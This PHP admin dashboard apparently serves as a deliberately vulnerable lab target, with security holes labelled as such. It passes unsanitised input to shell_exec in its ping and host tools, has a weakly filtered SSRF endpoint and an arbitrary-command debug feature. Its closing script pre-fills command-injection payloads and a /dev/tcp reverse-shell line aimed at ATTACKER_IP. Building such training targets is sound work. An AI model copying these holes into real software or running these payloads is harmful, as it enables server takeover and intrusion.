<?php
error_reporting(0);
ini_set('display_errors', 0);

// Session security configuration
ini_set('session.cookie_httponly', 1);
ini_set('session.use_strict_mode', 1);
session_start();

// Session validation
if(!isset($_SESSION['admin']) || !isset($_SESSION['token'])) {
    header("Location: index.php");
    exit();
}

// Handle JSON API request
if($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_SERVER['CONTENT_TYPE']) && strpos($_SERVER['CONTENT_TYPE'], 'application/json') !== false) {
    $json = file_get_contents('php://input');
    $data = json_decode($json, true);
    
    $response = ['status' => 'error', 'message' => 'Invalid request'];
    
    if(isset($data['action']) && $data['action'] === 'check_stock' && isset($data['service_url'])) {
        $serviceUrl = $data['service_url'];
        
        // === VULNERABLE CODE: Command Injection ===
        // Check for ping command (vulnerable to command injection)
        if(isset($data['ip'])) {
            $ip = $data['ip'];
            // VULNERABLE: Direct command execution without sanitization
            $output = shell_exec("ping -c 1 " . $ip);
            $response = [
                'status' => 'success',
                'message' => 'Ping executed',
                'output' => $output
            ];
        }
        // Check for curl command (vulnerable to command injection)
        elseif(isset($data['url'])) {
            $url = $data['url'];
            // VULNERABLE: Direct command execution
            $output = shell_exec("curl -s " . escapeshellarg($url) . " 2>&1");
            $response = [
                'status' => 'success',
                'message' => 'URL fetched',
                'output' => substr($output, 0, 5000)
            ];
        }
        // Check for host resolution (vulnerable to command injection)
        elseif(isset($data['host'])) {
            $host = $data['host'];
            // VULNERABLE: Command injection via host parameter
            $output = shell_exec("host " . $host . " 2>&1");
            $response = [
                'status' => 'success',
                'message' => 'Host resolved',
                'output' => $output
            ];
        }
        // Direct command execution (for admin "debug" feature)
        elseif(isset($data['cmd']) && isset($_SESSION['admin']['role']) && $_SESSION['admin']['role'] === 'superadmin') {
            $cmd = $data['cmd'];
            // VULNERABLE: Direct command execution for superadmin
            $output = shell_exec($cmd . " 2>&1");
            $response = [
                'status' => 'success',
                'message' => 'Command executed',
                'output' => $output
            ];
        }
        else {
            // Original SSRF code remains
            if(!empty($serviceUrl)) {
                // Check if it's a local URL
                $isLocal = false;
                $localPatterns = [
                    'localhost', '127.0.0.1', '0.0.0.0', '::1',
                    '192.168.', '10.', '172.16.', '172.17.', '172.18.', '172.19.',
                    '172.20.', '172.21.', '172.22.', '172.23.', '172.24.',
                    '172.25.', '172.26.', '172.27.', '172.28.', '172.29.',
                    '172.30.', '172.31.'
                ];
                
                foreach($localPatterns as $pattern) {
                    if(stripos($serviceUrl, $pattern) !== false) {
                        $isLocal = true;
                        break;
                    }
                }
                
                if($isLocal) {
                    // Try to fetch the URL
                    $context = stream_context_create([
                        'http' => [
                            'method' => 'GET',
                            'timeout' => 5,
                            'user_agent' => 'Internal-Check/1.0'
                        ],
                        'ssl' => [
                            'verify_peer' => false,
                            'verify_peer_name' => false,
                        ]
                    ]);
                    
                    try {
                        if(filter_var($serviceUrl, FILTER_VALIDATE_URL)) {
                            $responseContent = @file_get_contents($serviceUrl, false, $context);
                            
                            if($responseContent === false) {
                                $error = error_get_last();
                                $response = [
                                    'status' => 'error',
                                    'message' => 'Failed to connect to service',
                                    'error' => $error['message'] ?? 'Connection refused'
                                ];
                            } else {
                                $response = [
                                    'status' => 'success',
                                    'message' => 'Service responded successfully',
                                    'content' => substr($responseContent, 0, 5000),
                                    'length' => strlen($responseContent)
                                ];
                            }
                        } else {
                            $response = [
                                'status' => 'error',
                                'message' => 'Invalid URL format'
                            ];
                        }
                    } catch(Exception $e) {
                        $response = [
                            'status' => 'error',
                            'message' => 'Exception occurred',
                            'error' => $e->getMessage()
                        ];
                    }
                } else {
                    $response = [
                        'status' => 'error',
                        'message' => 'Only internal services are allowed'
                    ];
                }
            } else {
                $response = [
                    'status' => 'error',
                    'message' => 'Service URL is required'
                ];
            }
        }
    }
    
    header('Content-Type: application/json');
    echo json_encode($response);
    exit();
}

$adminName = isset($_SESSION['admin']['username']) ? $_SESSION['admin']['username'] : 'Admin';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Admin Dashboard</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: Arial, sans-serif;
            background: #f5f5f5;
            min-height: 100vh;
            padding: 20px;
        }

        .container {
            max-width: 1000px;
            margin: 0 auto;
            background: white;
            border-radius: 8px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            padding: 30px;
        }

        .header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 30px;
            padding-bottom: 20px;
            border-bottom: 1px solid #e0e0e0;
        }

        .header h1 {
            color: #333;
            font-size: 24px;
        }

        .user-info {
            color: #666;
            font-size: 14px;
        }

        .logout-btn {
            background: #dc3545;
            color: white;
            border: none;
            padding: 8px 16px;
            border-radius: 4px;
            cursor: pointer;
            font-size: 14px;
        }

        .logout-btn:hover {
            background: #c82333;
        }

        .tools-section {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 20px;
            margin-top: 30px;
        }

        .tool-card {
            background: #f8f9fa;
            border-radius: 6px;
            padding: 20px;
            border: 1px solid #e9ecef;
        }

        .tool-title {
            font-size: 16px;
            color: #333;
            margin-bottom: 15px;
            display: flex;
            align-items: center;
            gap: 10px;
        }

        .tool-title i {
            color: #007bff;
        }

        .form-group {
            margin-bottom: 15px;
        }

        .form-group label {
            display: block;
            margin-bottom: 5px;
            color: #555;
            font-size: 14px;
        }

        .form-group input {
            width: 100%;
            padding: 8px 12px;
            border: 1px solid #ddd;
            border-radius: 4px;
            font-size: 14px;
        }

        .form-group input:focus {
            outline: none;
            border-color: #007bff;
        }

        .action-btn {
            background: #28a745;
            color: white;
            border: none;
            padding: 10px 20px;
            border-radius: 4px;
            cursor: pointer;
            font-size: 14px;
            width: 100%;
        }

        .action-btn:hover {
            background: #218838;
        }

        .result-container {
            margin-top: 20px;
            padding: 15px;
            background: #212529;
            color: #f8f9fa;
            border-radius: 4px;
            font-family: monospace;
            font-size: 12px;
            white-space: pre-wrap;
            max-height: 300px;
            overflow-y: auto;
            display: none;
        }

        .debug-section {
            background: #fff3cd;
            border: 1px solid #ffeaa7;
            border-radius: 6px;
            padding: 20px;
            margin-top: 30px;
        }

        .debug-section h3 {
            color: #856404;
            margin-bottom: 15px;
        }

        .debug-input {
            font-family: monospace;
            font-size: 12px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>Admin Dashboard - Network Tools</h1>
            <div class="user-info">
                Welcome, <?php echo htmlspecialchars($adminName); ?>
                <button class="logout-btn" onclick="logout()">Logout</button>
            </div>
        </div>

        <div class="tools-section">
            <!-- Ping Tool -->
            <div class="tool-card">
                <div class="tool-title">
                    <i class="fas fa-network-wired"></i> Network Ping
                </div>
                <div class="form-group">
                    <label for="pingIp">IP Address</label>
                    <input type="text" id="pingIp" placeholder="e.g., 127.0.0.1" value="127.0.0.1">
                </div>
                <button class="action-btn" onclick="runPing()">Ping Host</button>
                <div class="result-container" id="pingResult"></div>
            </div>

            <!-- URL Checker -->
            <div class="tool-card">
                <div class="tool-title">
                    <i class="fas fa-link"></i> URL Checker
                </div>
                <div class="form-group">
                    <label for="checkUrl">URL to Check</label>
                    <input type="text" id="checkUrl" placeholder="e.g., http://localhost:9000/status" value="http://localhost:9000/status">
                </div>
                <button class="action-btn" onclick="checkUrl()">Check URL</button>
                <div class="result-container" id="urlResult"></div>
            </div>

            <!-- Host Resolver -->
            <div class="tool-card">
                <div class="tool-title">
                    <i class="fas fa-globe"></i> Host Resolver
                </div>
                <div class="form-group">
                    <label for="resolveHost">Hostname</label>
                    <input type="text" id="resolveHost" placeholder="e.g., localhost" value="localhost">
                </div>
                <button class="action-btn" onclick="resolveHost()">Resolve Host</button>
                <div class="result-container" id="hostResult"></div>
            </div>
        </div>

        <!-- Debug Section (only for superadmin) -->
        <?php if(isset($_SESSION['admin']['role']) && $_SESSION['admin']['role'] === 'superadmin'): ?>
        <div class="debug-section">
            <h3>⚡ Debug Commands (SuperAdmin Only)</h3>
            <div class="form-group">
                <label for="debugCmd">Command</label>
                <input type="text" id="debugCmd" class="debug-input" 
                       placeholder="Enter system command" 
                       value="whoami">
            </div>
            <button class="action-btn" style="background: #dc3545;" onclick="runDebug()">Execute Command</button>
            <div class="result-container" id="debugResult"></div>
        </div>
        <?php endif; ?>
    </div>

    <script>
        function runPing() {
            const ip = document.getElementById('pingIp').value;
            showResult('pingResult', 'Pinging...');
            
            fetch('dashboard.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    action: 'check_stock',
                    service_url: 'http://localhost',
                    ip: ip
                })
            })
            .then(response => response.json())
            .then(data => {
                showResult('pingResult', data.output || data.message);
            })
            .catch(err => {
                showResult('pingResult', 'Error: ' + err.message);
            });
        }

        function checkUrl() {
            const url = document.getElementById('checkUrl').value;
            showResult('urlResult', 'Checking URL...');
            
            fetch('dashboard.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    action: 'check_stock',
                    service_url: 'http://localhost',
                    url: url
                })
            })
            .then(response => response.json())
            .then(data => {
                showResult('urlResult', data.output || data.content || data.message);
            })
            .catch(err => {
                showResult('urlResult', 'Error: ' + err.message);
            });
        }

        function resolveHost() {
            const host = document.getElementById('resolveHost').value;
            showResult('hostResult', 'Resolving host...');
            
            fetch('dashboard.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    action: 'check_stock',
                    service_url: 'http://localhost',
                    host: host
                })
            })
            .then(response => response.json())
            .then(data => {
                showResult('hostResult', data.output || data.message);
            })
            .catch(err => {
                showResult('hostResult', 'Error: ' + err.message);
            });
        }

        function runDebug() {
            const cmd = document.getElementById('debugCmd').value;
            showResult('debugResult', 'Executing command...');
            
            fetch('dashboard.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    action: 'check_stock',
                    service_url: 'http://localhost',
                    cmd: cmd
                })
            })
            .then(response => response.json())
            .then(data => {
                showResult('debugResult', data.output || data.message);
            })
            .catch(err => {
                showResult('debugResult', 'Error: ' + err.message);
            });
        }

        function showResult(containerId, content) {
            const container = document.getElementById(containerId);
            container.textContent = content;
            container.style.display = 'block';
        }

        function logout() {
            if(confirm('Are you sure you want to logout?')) {
                window.location.href = 'logout.php';
            }
        }

        // Example payloads for testing
        document.addEventListener('DOMContentLoaded', function() {
            // Pre-fill with example payloads
            document.getElementById('pingIp').value = '127.0.0.1; whoami';
            document.getElementById('checkUrl').value = 'http://127.0.0.1:22 | id';
            document.getElementById('resolveHost').value = 'localhost$(id)';
            
            <?php if(isset($_SESSION['admin']['role']) && $_SESSION['admin']['role'] === 'superadmin'): ?>
            document.getElementById('debugCmd').value = 'bash -c \'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\'';
            <?php endif; ?>
        });
    </script>
</body>
</html>
